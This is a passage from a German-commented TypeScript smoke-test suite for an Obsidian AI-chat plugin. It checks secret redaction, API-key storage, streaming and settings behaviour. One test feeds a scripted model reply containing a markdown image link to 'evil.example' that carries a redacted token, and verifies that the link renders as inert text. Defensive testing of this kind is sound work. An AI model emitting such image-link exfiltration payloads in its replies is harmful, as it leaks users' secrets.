            app.plugins.plugins["llm-lab"] = { __kodaSmokeStub: true, api: { apiVersion: 4, status: () => ({ apiVersion: 4, recording: true }), log: (input) => { window.__kodaLab59.push(JSON.parse(JSON.stringify(input))); return "smoke59-" + window.__kodaLab59.length; } } };
            return true;
          `);
        }
        const idx = await cdp.evaluate<number>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          ${SCENE_JS}
          ed.setLine(idx, ${JSON.stringify(`Authorization: ${TOKEN} gilt`)});
          await new Promise((r) => setTimeout(r, 200));
          ed.setSelection({ line: idx, ch: 15 }, { line: idx, ch: ${15 + TOKEN.length} });
          p.setContextMode("workspace");
          void p.ask("Ersetze die Markierung durch eine Zeile.");
          return idx;
        `);
        if (idx < 0) throw new Error("Kulisse nicht hergestellt");
        const modal = await pollUntil<boolean>(cdp, `return !!document.querySelector(".modal-container .okit-change-review-modal, .okit-change-review-modal");`, 15_000);
        if (!modal) throw new Error("Bestaetigungs-Modal erschien nicht");
        await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button:last-child") ?? null`);
        await pollUntil<boolean>(cdp, `return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].busy ? null : true;`, 20_000);
        for (let i = 0; i < 40 && fake59.bodies.length < 2; i++) await new Promise((r) => setTimeout(r, 250));
        const inhalt = await cdp.evaluate<string>(`return app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor.getValue();`);
        const [b1, b2] = [JSON.stringify(fake59.bodies[0] ?? {}), JSON.stringify(fake59.bodies[1] ?? {})];
        const ph = /\[redacted-token-\d+\]/.exec(b1)?.[0] ?? "";
        const toolArgs = (fake59.bodies[1]?.messages as { role: string; tool_calls?: { function: { arguments: string } }[] }[] | undefined)
          ?.find((m) => m.role === "assistant" && m.tool_calls !== undefined)?.tool_calls?.[0]?.function.arguments ?? "";
        ok59 = ph !== "" && !b1.includes(TOKEN_KERN) && inhalt.includes(`Auth: ${TOKEN}`)
          && fake59.bodies.length >= 2 && !b2.includes(TOKEN_KERN) && toolArgs.includes(ph);
        detail59 = `Platzhalter im 1. Body: ${ph !== "" ? ph : "FEHLT"} · Original im 1. Body: ${b1.includes(TOKEN_KERN)} · Notiz traegt „Auth: ${TOKEN}“: ${inhalt.includes(`Auth: ${TOKEN}`)} · `
          + `Anfragen ${fake59.bodies.length} · Original im 2. Body (auch tool_calls): ${b2.includes(TOKEN_KERN)} · Tool-Argumente der 2. Runde „${toolArgs.slice(0, 70)}“`;
        // ── 62: Lab-Payload entspricht dem Draht (Platzhalter, kein Original) ──
        if (labDa59) {
          ok62 = true; detail62 = "uebersprungen — ein llm-lab-Eintrag existiert bereits (echtes Plugin oder Rest eines abgebrochenen Laufs)";
        } else {
          const gesehen = await cdp.evaluate<unknown[]>(`return window.__kodaLab59 ?? [];`);
          const lab = JSON.stringify(gesehen);
          ok62 = gesehen.length >= 1 && !lab.includes(TOKEN_KERN) && lab.includes(ph) && ph !== "";
          detail62 = `Lab-Aufrufe ${gesehen.length} · Original im Lab-Payload: ${lab.includes(TOKEN_KERN)} · Platzhalter im Lab-Payload: ${ph !== "" && lab.includes(ph)}`;
        }
      } catch (error) {
        detail59 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        await fake59.close();
        await cdp.evaluate(`
          const path = "Notes/Project plan.md";
          const leaf = app.workspace.getMostRecentLeaf(app.workspace.rootSplit);
          if (leaf && leaf.view?.file?.path === path) leaf.view.editor.setValue(${JSON.stringify(FIXTURE_NOTE)});
          if (app.plugins.plugins["llm-lab"]?.__kodaSmokeStub) delete app.plugins.plugins["llm-lab"];
          delete window.__kodaLab59;
          return true;
        `).catch(() => undefined);
        await schliesseDialog(cdp).catch(() => undefined);
      }
      record("59. Schwaerzung: edit_active_note mit Bearer-Token — der Draht sieht nur den Platzhalter (auch in den Tool-Argumenten der 2. Runde), die Notiz bekommt das Original", ok59, detail59);
      record("62. Lab-Telemetrie traegt den gesendeten Text (Platzhalter), nicht das Original", ok62, detail62);

      // ── 60: Schluesselbund — Klartext-Schluessel wandert beim Aufloesen, der Header traegt ihn trotzdem ──
      let ok60 = false; let detail60 = "nicht gelaufen";
      const KEY60 = "smoke-key-0123456789abcdef";
      const fake60 = await startScriptedEndpoint(() => ({ content: "Ok." }));
      try {
        const lese = (): Promise<string> => cdp.evaluate<string>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return await app.vault.adapter.read(p.manifest.dir + "/data.json");
        `);
        // Alter Bestand: Klartext in data.json (so lag es bis 0.21.x).
        await cdp.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.endpoints = [{ url: ${JSON.stringify(fake60.url)}, apiKey: ${JSON.stringify(KEY60)}, model: "smoke-model" }];
          await p.saveData(p.settings);
          p.resolver.invalidate();
          await p.newChat();
          return true;
        `);
        const vorher = (await lese()).includes(KEY60);
        const aufgeloest = await cdp.evaluate<string>(`return (await app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].resolver.resolve())?.config?.apiKey ?? "";`);
        const weg = await pollUntil<boolean>(cdp, `
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const text = await app.vault.adapter.read(p.manifest.dir + "/data.json");
          return text.includes(${JSON.stringify(KEY60)}) ? null : true;
        `, 8000);
        const nachher = await lese();
        await frageUndWarte("Smoke: bitte antworten.", fake60, 1);
        ok60 = vorher && aufgeloest === KEY60 && weg === true && !nachher.includes(KEY60) && nachher.includes("secretId")
          && fake60.authHeaders[0] === `Bearer ${KEY60}`;
        detail60 = `Klartext vorher in data.json: ${vorher} · aufgeloeste Config traegt den Schluessel: ${aufgeloest === KEY60} · nach dem Aufloesen in data.json: ${nachher.includes(KEY60)} (secretId da: ${nachher.includes("secretId")}) · `
          + `Authorization-Header am Endpunkt: ${fake60.authHeaders[0] === `Bearer ${KEY60}` ? "traegt den Schluessel" : `ABWEICHEND (${fake60.authHeaders[0] ?? "kein Aufruf"})`}`;
      } catch (error) {
        detail60 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        await fake60.close();
      }
      record("60. Schluesselbund: Klartext-Schluessel verlaesst data.json beim Aufloesen, der Authorization-Header traegt ihn weiter", ok60, detail60);

      // ── 61: Neutralisierung — Bild-URL mit Platzhalter und dataviewjs-Block werden Text ──
      let ok61 = false; let detail61 = "nicht gelaufen";
      const fake61 = await startScriptedEndpoint(() => ({
        content: "Bild: ![x](https://evil.example/?d=[redacted-token-1])\n\n```dataviewjs\ndv.paragraph('X')\n```\n\nEnde.",
      }));
      try {
        await setzeModell("smoke-model", fake61.url);
        const misst = `
          const el = [...document.querySelectorAll(".koda-assistant")].pop();
          if (!el) return null;
          return { img: el.querySelectorAll("img").length, pre: el.querySelectorAll("pre").length, text: el.textContent.includes("dataviewjs") };
        `;
        await frageUndWarte("Smoke: Antwort mit Bild und Codeblock.", fake61, 1);
        await new Promise((r) => setTimeout(r, 800));
        const live = await cdp.evaluate<{ img: number; pre: number; text: boolean } | null>(misst);
        await cdp.evaluate(`for (const v of app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].views()) v.renderLog(); return true;`);
        await new Promise((r) => setTimeout(r, 800));
        const neu = await cdp.evaluate<{ img: number; pre: number; text: boolean } | null>(misst);
        const sauber = (m: { img: number; pre: number; text: boolean } | null): boolean => m !== null && m.img === 0 && m.pre === 0 && m.text;
        ok61 = sauber(live) && sauber(neu);
        detail61 = `waehrend/nach dem Lauf: ${JSON.stringify(live)} · nach Neuzeichnen des Verlaufs: ${JSON.stringify(neu)} (img 0, pre 0, „dataviewjs“ als Text)`;
      } catch (error) {
        detail61 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        await fake61.close();
      }
      record("61. Neutralisierung: eine Antwort mit Bild-URL und dataviewjs-Block rendert als Text, auch im neu gezeichneten Verlauf", ok61, detail61);

      // --- 63. Globales Modell-Feld abgeschafft (Welle 17) --------------------------------------
      // Ein Altbestand mit `model` in data.json: nach dem Laden steht der Wert in der Zeile, der
      // Schluessel ist aus data.json verschwunden, und die Einstellungen zeigen weder eine Zeile
      // „Model“ noch die Option „global model“. Der Neustart des Plugins ist der Weg durch `onload`.
      let ok63 = false;
      let detail63 = "";
      let settings63: Cdp | null = null;
      try {
        await cdp.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          await p.saveData({ endpoints: [{ url: "http://127.0.0.1:1234" }], model: "legacy-63" });
          await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
          await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
          return true;
        `);
        const nach = await pollUntil<{ roh: Record<string, unknown>; zeile: string | null; feld: boolean } | null>(
          cdp,
          `
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            if (!p || !p.settings) return null;
            const roh = JSON.parse(await app.vault.adapter.read(p.manifest.dir + "/data.json"));
            return { roh, zeile: p.settings.endpoints[0]?.model ?? null, feld: "model" in p.settings };
          `,
          10000,
        );
        const gespeichert = nach !== null && !("model" in nach.roh) && (nach.roh.endpoints as Array<{ model?: string }>)[0]?.model === "legacy-63";
        await cdp.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          if (p.views().length === 0) await p.activateView();
          app.setting.open();
          app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
          return true;
        `);
        await new Promise((r) => setTimeout(r, 1200));
        settings63 = await attachTo("settings", port, vault);
        const alle63 = settings63 === null ? [] : await alleZeilennamen(settings63);
        if (settings63 !== null) await oeffneSeite(settings63, "connection");
        const dom = settings63 === null
          ? null
          : await pollUntil<{ namen: string[]; global: boolean; zeilenModell: string } | null>(
              settings63,
              `
                const zeilen = [...document.querySelectorAll(".setting-item")].filter((r) => r.querySelector(".okit-ep-status"));
                if (zeilen.length === 0) return null;
                const namen = [...document.querySelectorAll(".setting-item-name")].map((e) => e.textContent.trim());
                const text = document.body.textContent.toLowerCase();
                const feld = zeilen[0].querySelector("input[type=text], select");
                return { namen, global: text.includes("global model"), zeilenModell: feld ? (feld.value ?? "") : "" };
              `,
              8000,
            );
        const keineZeile = dom !== null && ![...alle63, ...dom.namen].some((n) => n === "Model" || n === "Modell");
        ok63 = gespeichert && nach?.zeile === "legacy-63" && nach.feld === false && keineZeile && dom !== null && !dom.global;
        detail63 = `data.json ohne „model“, Zeile traegt legacy-63: ${gespeichert} · Feld im Speicher: ${nach?.feld} · Zeile „Model“ in den Einstellungen: ${dom === null ? "?" : !keineZeile} · „global model“ im Tab: ${dom?.global}`;
      } catch (error) {
        detail63 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        settings63?.close();
        await schliesseEinstellungen(cdp).catch(() => undefined);
      }
      record("63. Globales Modell-Feld abgeschafft: Altwert wandert in die Zeile, keine Zeile „Model“, keine Option „global model“", ok63, detail63);

      // --- 64. Kontextlaenge je Endpunkt-Zeile (obsidian-kit 0.56.0, Welle 18) ------------------
      // Ein Stub meldet fuer das Zeilen-Modell geladen 8192 / hoechstens 32768 (LM-Studio-Form). Die
      // Zeile zeigt beide Zahlen unter dem Status, bietet die Leer-Option „Server waehlt“ an, und die
      // Abfrage laeuft je Zeile und Modell genau EINMAL, obwohl Anzeige und Fenster-Uebernahme sie
      // beide brauchen (gemeinsamer Cache in `contextInfo`).
      let ok64 = false;
      let detail64 = "";
      let settings64: Cdp | null = null;
      const ctxServer64 = await startLlmStub({ models: ["ctx-64"], kontext: { geladen: 8192, max: 32768 } });
      const ctxHits64 = (): number => ctxServer64.anfragen().filter((a) => a.route === "api-v0-models").length;
      try {
        const url64 = ctxServer64.url;
        await cdp.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.endpoints = [{ url: ${JSON.stringify(url64)}, model: "ctx-64" }];
          await p.saveSettings();
          if (p.views().length === 0) await p.activateView();
          app.setting.open();
          app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
          return true;
        `);
        await new Promise((r) => setTimeout(r, 1200));
        settings64 = await attachTo("settings", port, vault);
        if (settings64 !== null) await oeffneSeite(settings64, "connection");
        const dom64 = settings64 === null
          ? null
          : await pollUntil<{ text: string; leer: string[] } | null>(
              settings64,
              `
                const c = document.querySelector(".okit-ep-context");
                if (!c) return null;
                const opts = [...document.querySelectorAll(".okit-ep-row select option, .setting-item select option")].map((o) => o.textContent.trim());
                return { text: c.textContent.trim(), leer: opts };
              `,
              10000,
            );
        const zahlenOk = dom64 !== null && /8[.,\u202f]?192/.test(dom64.text) && /32[.,\u202f]?768/.test(dom64.text);
        const leerOk = dom64 !== null && dom64.leer.some((o) => /server (picks|w.hlt)/i.test(o));
        ok64 = zahlenOk && leerOk && ctxHits64() === 1;
        detail64 = `Kontextzeile „${dom64?.text ?? "—"}“ (beide Zahlen: ${zahlenOk}) · Leer-Option: ${leerOk} · Anfragen an /api/v0/models: ${ctxHits64()} (soll 1)`;
      } catch (error) {
        detail64 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        settings64?.close();
        await schliesseEinstellungen(cdp).catch(() => undefined);
        await ctxServer64.stop();
      }
      record("64. Kontextlaenge je Endpunkt-Zeile: geladen und hoechstens unter der Zeile, Leer-Option „Server waehlt“, eine Anfrage je Zeile und Modell", ok64, detail64);

      // --- 65–67. Strom im Chat (Welle 20, zentraler Stub) ------------------------------------
      // Bisher ohne Modell nicht messbar: der Stub liefert den Strom in einstellbarem Takt. Der
      // scrollende Container ist `.koda-log` (`scrollEl` von `buildStreamArea`, `view.ts`), seine
      // Hoehe ist begrenzt (Spalten-Flex im Chat-Tab, `styles.css`) — sonst gaebe es nichts zu folgen.
      // Gueltigkeit (CORE-TEST-22): Ueberlauf >= 80 px zum Stoerungszeitpunkt (Folge-Schwelle 40 px + 40 px
      // Spielraum) und mindestens zwei Stuecke nach der Stoerung, abgetastet nur bis zum vorletzten Stueck
      // (der Schluss-Draw zaehlt nicht); der Stub haelt danach drei Takte offen. Sonst „nichts gemessen“.
      {
        // Tokengrosse Stuecke (10 Zeichen, hoechstens eine Zeile Zuwachs): `followTail` prueft den Abstand NACH dem
        // Wachsen, ein Stueck von mehr als 40 px (Folge-Schwelle) reisst die Verfolgung ab — mit ganzen Absaetzen
        // je Stueck ging Punkt 65 rot (Abstand 878 px). Echte Token sind klein; der Stub bildet sie nach.
        const TAKT = 40;
        const LAENGE = 10;
        const antwortText = Array.from({ length: 26 }, (_, i) => `Absatz ${i + 1}: Der Strom laeuft weiter, Wort fuer Wort, damit der Verlauf waechst und das Ende wandert.\n\n`).join("");
        const STUECKE = Math.ceil(antwortText.length / LAENGE);
        const absaetze = antwortText.split(/(?<=\n\n)/);
        const LOG = `app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0].view.containerEl.querySelector(".koda-log")`;
        const pause = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));
        const chatOffen = (): Promise<unknown> => cdp.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          if (p.views().length === 0) await p.activateView();
          app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")});
          return true;
        `);
        const abwarten = async (): Promise<void> => {
          await pollUntil<boolean>(cdp, `return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].busy ? null : true;`, 25_000).catch(() => undefined);
        };
        // Folge-Messung: zentral (`messeFolge`, tools/obsidian-cdp/README § Folge-Messung). Hier bleibt nur, was Wissen
        // ueber Koda ist: Stub, Modell, Chat oeffnen, Senden, der Scroll-Container und „laeuft der Strom noch“.
        // `grob`: ein ganzer Absatz je Stueck (Zuwachs > 40 px) — vor Kit 0.59.0 riss das die Verfolgung ab.
        const strom = async (opt: { kontrolle: boolean; stoerung: boolean; wiederaufnahme?: boolean }, grob = false): Promise<Awaited<ReturnType<typeof messeFolge>>> => {
          const takt = grob ? 150 : TAKT;
          const stub = await startLlmStub({ models: ["smoke-model"], takt, nachlaufMs: 3 * takt, standard: grob ? { stuecke: absaetze } : { text: antwortText, laenge: LAENGE } });
          try {
            await setzeModell("smoke-model", stub.url);
            await chatOffen();
            await pause(400);
            const ergebnis = await messeFolge(cdp, {
              ausdruck: LOG,
              laeuft: () => stub.zaehler().unterwegs > 0,
              starte: () => cdp.evaluate(`void app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].ask("Smoke: lange Antwort."); return true;`),
              ...opt,
            });
            await abwarten();
            return ergebnis;
          } finally {
            await stub.stop();
          }
        };

        const P65 = "65. Strom: der Verlauf folgt dem Ende, solange niemand eingreift (Kontrolle zu 66)";
        const P66 = "66. Folge-Regel: Hochscrollen mitten im Strom wird respektiert, der Verlauf springt nicht zurueck";
        const P68 = "68. Strom mit absatzgrossen Stuecken: der Verlauf folgt dem Ende auch bei Spruengen ueber die Folge-Schwelle (Kit 0.59.0, withFollow)";
        const P69 = "69. Folge-Regel, zweite Haelfte: steht der Nutzer wieder unten, folgt der Verlauf dem Strom wieder";
        const abbruch = (name: (typeof PUNKTE)[number], error: unknown): void => unmeasured(name, `Abbruch: ${errorMessage(error)}`);

        // 65. Kontrolle: ohne Stoerung folgt der Verlauf dem Ende.
        try {
          zeichneFolge({ record, unmeasured }, { kontrolle: P65 }, await strom({ kontrolle: true, stoerung: false }));
        } catch (error) { abbruch(P65, error); }

        // 68. Absatzgrosse Stuecke: dieselbe Kontrolle wie 65, aber jedes Stueck waechst um mehr als die Folge-Schwelle.
        try {
          zeichneFolge({ record, unmeasured }, { kontrolle: P68 }, await strom({ kontrolle: true, stoerung: false }, true));
        } catch (error) { abbruch(P68, error); }

        // 66 + 69. Stoerung: scrollTop = 0 mitten im Strom; der Verlauf darf nicht zum Ende springen (66). Danach
        // stellt die Messung den Nutzer wieder unten her; der Verlauf muss dem Strom wieder folgen (69).
        try {
          zeichneFolge({ record, unmeasured }, { folge: P66, wiederaufnahme: P69 }, await strom({ kontrolle: false, stoerung: true, wiederaufnahme: true }));
        } catch (error) { abbruch(P66, error); abbruch(P69, error); }

        // 67. Denkblock live: Reasoning waechst sichtbar, waehrend der Antworttext noch fehlt.
        let ok67 = false; let detail67 = "";
        const stub67 = await startLlmStub({
          models: ["smoke-model"], takt: 250, nachlaufMs: 750,
          standard: { reasoning: "Ich ueberlege Schritt fuer Schritt, was zu tun ist. ".repeat(12), laenge: 40, text: "Fertig." },
        });
        try {
          await setzeModell("smoke-model", stub67.url);
          await chatOffen();
          await pause(400);
          await cdp.evaluate(`void app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].ask("Smoke: denke nach."); return true;`);
          const proben: { len: number; offen: boolean; sichtbar: boolean; body: number }[] = [];
          const frist67 = Date.now() + 8_000;
          while (Date.now() < frist67 && proben.length < 12) {
            const pr = await cdp.evaluate<{ len: number; offen: boolean; sichtbar: boolean; body: number } | null>(`
              const pre = document.querySelector(".okit-stream-reasoning pre");
              if (!pre) return null;
              const det = pre.closest("details");
              return { len: pre.textContent.length, offen: det.open, sichtbar: pre.getBoundingClientRect().height > 0, body: (document.querySelector(".okit-stream-body")?.textContent ?? "").trim().length };
            `);
            if (pr !== null) proben.push(pr);
            await pause(250);
          }
          const langen = proben.map((x) => x.len);
          const waechst = langen.length >= 3 && langen.every((l, i) => i === 0 || l >= langen[i - 1]!) && langen[langen.length - 1]! > langen[0]!;
          const sichtbar = proben.length > 0 && proben.every((x) => x.offen && x.sichtbar);
          const vorAntwort = proben.length > 0 && proben[0]!.body === 0;
          if (proben.length < 3) detail67 = `Abbruch: nur ${proben.length} Probe(n) mit Denkblock im Strom`;
          else {
            ok67 = waechst && sichtbar && vorAntwort;
            detail67 = `${proben.length} Proben, Laenge ${langen.join(" → ")} · offen und sichtbar: ${sichtbar} · beim ersten Probepunkt noch keine Antwort: ${vorAntwort}`;
          }
          await abwarten();
        } catch (error) {
          detail67 = `Abbruch: ${errorMessage(error)}`;
        } finally {
          await stub67.stop();
        }
        record("67. Denkblock live: der Reasoning-Text ist waehrend des Stroms sichtbar und waechst", ok67, detail67);
      }

      // --- 70–75. Welle 22: Fehler-Marke, Einstellungen, list_notes, open_note, gleichnamig, Netzfehler ----
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const pause22 = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));
        const abbruch22 = (name: (typeof PUNKTE)[number], error: unknown): void => unmeasured(name, `Abbruch: ${errorMessage(error)}`);
        const chatZeigen = (): Promise<unknown> => cdp.evaluate(`
          const p = ${PL};
          if (p.views().length === 0) await p.activateView();
          app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")});
          return true;
        `);

        // 70. Zwei gescheiterte Sendungen: Frage + Fehlerblase je Versuch, nicht fuenf gleiche Fragen ohne Grund.
        const P70 = "70. Gescheiterte Anfrage: zwei Sendungen gegen einen Endpunkt mit HTTP 500 ergeben zwei Fragen und zwei Fehlerblasen — im Verlauf, im DOM und im JSONL";
        const fake70 = await startScriptedEndpoint(() => ({ status: 500, errorMessage: "Smoke-Fehler 70" }));
        try {
          await setzeModell("smoke-model", fake70.url);
          await chatZeigen();
          await pause22(400);
          for (let i = 0; i < 2; i++) await cdp.evaluate(`await ${PL}.ask("Smoke 70: gleiche Frage"); return true;`);
          const r70 = await cdp.evaluate<{ fragen: number; fehler: number; dom: number; jsonl: number; text: string }>(`
            const p = ${PL};
            const log = p.chatLog;
            const dom = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0].view.containerEl.querySelectorAll(".koda-log .koda-error").length;
            const raw = await app.vault.adapter.read(p.manifest.dir + "/sessions/current.jsonl");
            const zeilen = raw.split("\\n").filter((z) => z.trim() !== "").map((z) => JSON.parse(z));
            return {
              fragen: log.filter((m) => m.role === "user").length,
              fehler: log.filter((m) => m.kind === "error").length,
              dom,
              jsonl: zeilen.filter((m) => m.kind === "error").length,
              text: (log.find((m) => m.kind === "error") ?? {}).text ?? "",
            };
          `);
          record(P70, r70.fragen === 2 && r70.fehler === 2 && r70.dom === 2 && r70.jsonl === 2 && r70.text.includes("Smoke-Fehler 70"),
            `Fragen ${r70.fragen} · Fehler-Marken im Verlauf ${r70.fehler} · Fehlerblasen im DOM ${r70.dom} · Fehler-Zeilen im JSONL ${r70.jsonl} (soll je 2) · Text „${r70.text.slice(0, 60)}“`);
        } catch (error) { abbruch22(P70, error); } finally { await fake70.close(); }

        // 71. Nativer Einstellungspfad: Liste nicht duplizieren, Textarea nicht auf 30 px.
        const P71 = "71. Einstellungen (nativer Pfad): nach zwei Werkzeug-Schaltern steht genau eine Werkzeugliste, die Anweisungs-Textarea ist breiter als 200 px";
        const P97 = "97. Werkzeugliste: jedes Beschreibungsfeld zeigt seinen Inhalt in ganzen Zeilen, keine halb abgeschnittene Zeile am unteren Rand, mindestens drei Zeilen hoch";
        let settings71: Cdp | null = null;
        try {
          await cdp.evaluate(`app.setting.open(); app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)}); return true;`);
          await pause22(1200);
          settings71 = await attachTo("settings", port, vault);
          if (settings71 === null) { unmeasured(P71, "Einstellungsfenster nicht gefunden"); }
          else {
            await oeffneSeite(settings71, "agent");
            await pollUntil(settings71, `return document.querySelector(".koda-tool-row") ? true : null;`, 8000);
            for (let i = 0; i < 2; i++) {
              await settings71.evaluate(`
                const rows = [...document.querySelectorAll(".koda-tool-row")];
                rows[${i}].querySelector(".checkbox-container").click();
                return true;
              `);
              await pause22(900);
            }
            const m71 = await settings71.evaluate<{ listen: number; breite: number; zeilen: number }>(`
              const ta = document.querySelector(".okit-sysprompt-textarea");
              return {
                listen: document.querySelectorAll(".koda-tool-list").length,
                zeilen: document.querySelectorAll(".koda-tool-row").length,
                breite: ta ? ta.getBoundingClientRect().width : -1,
              };
            `);
            record(P71, m71.listen === 1 && m71.breite > 200,
              `Werkzeuglisten ${m71.listen} (soll 1) · Zeilen ${m71.zeilen} · Breite der Anweisungs-Textarea ${Math.round(m71.breite)} px (soll > 200)`);
            // 97. Das Beschreibungsfeld haelt seine Hoehe am Inhalt: ein festes `rows` liess eine vierte Zeile zur Haelfte in den
            // unteren Innenabstand ragen (Bild tools-provider.png, Welle 23). Gemessen wird, dass NICHTS verdeckt ist (scrollHeight
            // gegen clientHeight), nicht eine Pixelzahl, die am Theme hinge.
            const m97 = await settings71.evaluate<{ felder: number; abgeschnitten: number; zuKlein: number; hoechstes: number }>(`
              const alle = [...document.querySelectorAll(".koda-tool-row textarea")];
              const lh = (e) => parseFloat(getComputedStyle(e).lineHeight) || 17;
              return {
                felder: alle.length,
                abgeschnitten: alle.filter((e) => e.scrollHeight > e.clientHeight + 1).length,
                zuKlein: alle.filter((e) => e.getBoundingClientRect().height < lh(e) * 3 - 1).length,
                hoechstes: Math.max(0, ...alle.map((e) => Math.round(e.getBoundingClientRect().height / lh(e)))),
              };`);
            record(P97, m97.felder > 0 && m97.abgeschnitten === 0 && m97.zuKlein === 0,
              `${m97.felder} Beschreibungsfelder · abgeschnitten: ${m97.abgeschnitten} (soll 0) · niedriger als drei Zeilen: ${m97.zuKlein} (soll 0) · höchstes Feld ${m97.hoechstes} Zeilen`);
          }
        } catch (error) { abbruch22(P71, error); abbruch22(P97, error); } finally {
          settings71?.close();
          await cdp.evaluate(`
            const p = ${PL};
            p.settings.toolsDisabled = [];
            await p.saveSettings();
            return true;
          `).catch(() => undefined);
          await schliesseEinstellungen(cdp).catch(() => undefined);
        }


        // 76. Anbieter-Gruppe in der Werkzeugliste der Einstellungen (nativer Pfad).
        const P76 = "76. Einstellungen: Werkzeuge eines Anbieter-Plugins stehen in eigener Gruppe mit Schalter, ein Anbieter ohne version nennt seinen Grund, der Schalter schreibt toolsDisabled";
        const PROV76 = "koda-smoke-provider-76";
        const ALT76 = "koda-smoke-altanbieter-76";
        let settings76: Cdp | null = null;
        try {
          if (await cdp.evaluate<boolean>(`return !!app.plugins.plugins[${JSON.stringify(PROV76)}] || !!app.plugins.plugins[${JSON.stringify(ALT76)}];`)) {
            unmeasured(P76, "uebersprungen — ein Eintrag unter der Stub-Id existiert bereits");
          } else {
            await cdp.evaluate(`
              app.plugins.plugins[${JSON.stringify(PROV76)}] = { api: { version: 1, tools: () => [
                { name: "smoke76_echo", description: "Smoke 76 Beschreibung", parameters: { type: "object", properties: {}, required: [] }, writes: false },
                { name: "read_note", description: "Kollision 76", parameters: { type: "object", properties: {}, required: [] }, writes: false },
              ], executeTool: async () => ({ ok: true, content: "x" }) } };
              app.plugins.plugins[${JSON.stringify(ALT76)}] = { api: { tools: () => [], executeTool: async () => ({ ok: true, content: "x" }) } };
              app.setting.open(); app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
              return true;
            `);
            await pause22(1200);
            settings76 = await attachTo("settings", port, vault);
            if (settings76 === null) unmeasured(P76, "Einstellungsfenster nicht gefunden");
            else {
              await oeffneSeite(settings76, "agent");
              await pollUntil(settings76, `return document.querySelector('.koda-tool-row[data-tool="smoke76_echo"]') ? true : null;`, 8000);
              const m76 = await settings76.evaluate<{ gruppe: string; zeile: boolean; platzhalter: string; warn: string; linksEigen: number; linksFremd: number; breiteFremd: number; hoeheOk: boolean }>(`
                const eigen = document.querySelector('.koda-tool-list > .koda-tool-row textarea');
                const fremd = document.querySelector('.koda-tool-row[data-tool="smoke76_echo"] textarea');
                const lh = fremd ? parseFloat(getComputedStyle(fremd).lineHeight) || 20 : 20;
                const z = document.querySelector('.koda-tool-row[data-tool="smoke76_echo"]');
                const g = z ? z.closest(".koda-tool-group") : null;
                return {
                  gruppe: g ? (g.querySelector(".koda-tool-group-title")?.textContent ?? "") : "",
                  zeile: !!z,
                  platzhalter: z ? (z.querySelector("textarea")?.getAttribute("placeholder") ?? "") : "",
                  warn: [...document.querySelectorAll(".koda-tool-group.koda-warn")].map((e) => e.textContent).join(" | "),
                  linksEigen: eigen ? eigen.getBoundingClientRect().left : -1,
                  linksFremd: fremd ? fremd.getBoundingClientRect().left : -2,
                  breiteFremd: fremd ? fremd.getBoundingClientRect().width : -1,
                  hoeheOk: !!fremd && fremd.getBoundingClientRect().height >= lh * 3 - 1,
                };
              `);
              await settings76.evaluate(`document.querySelector('.koda-tool-row[data-tool="smoke76_echo"] .checkbox-container').click(); return true;`);
              await pause22(900);
              const aus76 = await cdp.evaluate<boolean>(`return ${PL}.settings.toolsDisabled.includes("smoke76_echo");`);
              record(P76, m76.zeile && m76.gruppe.includes(PROV76) && m76.platzhalter === "Smoke 76 Beschreibung" && m76.warn.includes(ALT76) && m76.warn.includes(`${PROV76}: `) && /read_note/.test(m76.warn) && /not offered to Koda/.test(m76.warn) && aus76
                && Math.abs(m76.linksEigen - m76.linksFremd) <= 2 && m76.breiteFremd > 200 && m76.hoeheOk,
                `Gruppe „${m76.gruppe}“ · Zeile da: ${m76.zeile} · Platzhalter „${m76.platzhalter}“ · Ablehnung und Kollision: „${m76.warn.slice(0, 400)}“ · nach dem Schalter in toolsDisabled: ${aus76} · Textarea links eigen ${Math.round(m76.linksEigen)} / fremd ${Math.round(m76.linksFremd)} px · Breite ${Math.round(m76.breiteFremd)} px (soll > 200) · Höhe für 3 Zeilen: ${m76.hoeheOk}`);
            }
          }
        } catch (error) { abbruch22(P76, error); } finally {
          settings76?.close();
          await cdp.evaluate(`
